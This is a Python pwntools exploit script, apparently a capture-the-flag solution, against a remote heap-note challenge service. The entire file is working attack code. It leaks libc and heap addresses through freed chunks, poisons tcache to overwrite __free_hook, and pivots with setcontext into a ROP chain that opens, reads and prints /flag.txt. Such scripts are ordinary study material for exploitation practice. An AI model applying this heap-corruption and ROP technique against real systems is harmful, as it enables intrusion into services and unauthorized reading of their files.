#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
# context.log_level = 'debug'

# io = remote('127.0.0.1', 9000)
io = remote('0.cloud.chals.io', 22072)

def new(size, data):
    io.sendlineafter(b'cmd> ', b'1')
    io.sendlineafter(b'size: ', str(size).encode())
    io.sendafter(b'content: ', data.ljust(size, b'\0'))

def edit(idx, data):
    io.sendlineafter(b'cmd> ', b'2')
    io.sendlineafter(b'idx: ', str(idx).encode())
    io.sendlineafter(b'len: ', str(len(data)).encode())
    io.sendafter(b'content: ', data)

def show(idx):
    io.sendlineafter(b'cmd> ', b'3')
    io.sendlineafter(b'idx: ', str(idx).encode())
    return io.recvuntil(b'\n[+] slot', drop=True)

def delete(idx):
    io.sendlineafter(b'cmd> ', b'4')
    io.sendlineafter(b'idx: ', str(idx).encode())

new(0x500, b'A')
new(0x40, b'G')
new(0x60, b'X')
new(0x60, b'Y')
new(0x400, b'N')
new(0x48, b'1')
new(0x48, b'2')
new(0x88, b'3')
new(0x88, b'4')

for i in [0, 2, 3, 5, 6, 7, 8]:
    delete(i)

libc = u64(show(0)[:8]) - 0x1ed010
heap = u64(show(3)[8:16]) - 0x10
log.info('libc: ' + hex(libc))
log.info('heap: ' + hex(heap))

buf = heap + 0xeb0
note = heap + 0x8e0

free_hook = libc + 0x1eee48
setcontext = libc + 0x54f5d
call_rdi_40 = libc + 0x8e738
load_rdi = libc + 0x9e64c
load_rdx = libc + 0x151bb0

pop_rdi = libc + 0x23b6a
pop_rsi = libc + 0x2601f
pop_rax = libc + 0x36174
pop_rdx_r12 = libc + 0x119431
syscall = libc + 0x630a9
ret = libc + 0x22679

rop = flat(
    pop_rdi, 3, pop_rax, 3, syscall,
    pop_rdi, note + 0x60, pop_rsi, 0, pop_rax, 2, syscall,
    pop_rdi, 3, pop_rsi, buf + 0x200, pop_rdx_r12, 0x600, 0, pop_rax, 0, syscall,
    pop_rdi, 4, pop_rsi, buf + 0x200, pop_rdx_r12, 0x600, 0, pop_rax, 1, syscall,
)

edit(4, flat({
    0x08: note + 0x100,
    0x40: load_rdx,
    0x60: b'/flag.txt\0',
    0x120: setcontext,
    0x1a0: note + 0x300,
    0x1a8: ret,
    0x300: rop,
}, filler=b'\0'))

edit(6, p64(buf + 0x40))
new(0x48, b'B')
new(0x48, p64(load_rdi) + p64(note))

edit(8, p64(free_hook))
new(0x88, b'C')
# pause()
new(0x88, p64(call_rdi_40))

io.interactive()
